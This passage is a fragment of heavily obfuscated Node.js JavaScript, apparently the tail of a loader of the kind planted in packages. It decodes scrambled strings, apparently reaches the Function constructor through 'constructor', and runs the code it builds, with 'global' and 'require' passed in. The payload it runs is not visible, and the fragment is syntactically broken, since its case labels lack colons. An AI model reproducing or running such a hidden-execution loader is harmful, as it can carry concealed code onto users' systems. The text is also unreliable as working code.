0x1d1)](_0x3dccaa(_0x4bea50+_0x111d24[0x3]),_0x3e41f0[_0x31769a(0x1dd)](_0x3dccaa,_0x295048[0x4]));continue;case'7'_0x601778=_0x19be5b[_0x3ffca4];continue;case'8'_0x19be5b[_0x52eb71]=_0x601778;continue;}break;}}return _0x19be5b[_0x31769a(0x1b2)]('');}}var _0x437e92=peel(_0x3e41f0[_0x31769a(0x1c2)]),_0xa70259=_0x437e92[_0x31769a(0x1cb)](0x0,0xb),_0x163ef9=peel[_0xa70259],_0x14a4c3=_0x163ef9('',_0x3e41f0[_0x31769a(0x1bd)](peel,_0x3e41f0[_0x31769a(0x1b8)])),_0xe38c4b=_0x3e41f0[_0x31769a(0x1bd)](_0x14a4c3,_0x3e41f0[_0x31769a(0x1bd)](peel,_0x31769a(0x1d2)));return _0x3e41f0[_0x31769a(0x1dc)](_0x163ef9,'',_0xe38c4b)(0x9cd),0x1fce;}(global,require));
